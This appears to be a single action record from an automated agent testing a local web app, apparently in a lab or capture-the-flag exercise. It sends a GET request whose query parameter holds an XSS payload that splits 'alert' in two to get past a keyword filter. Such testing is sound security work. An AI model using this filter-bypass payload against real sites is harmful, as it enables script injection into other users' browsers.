# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 'Sorry you can't use' if literal 'alert' substring detection is on full input; pass if only exact-token match","directly_call_identifier":"test_concat_alert_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003csvg onload=window['al'+'ert']('XSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32861/page"},"next_movements":[{"id":"xss_bypass_probe","op":"doing"}]}
```

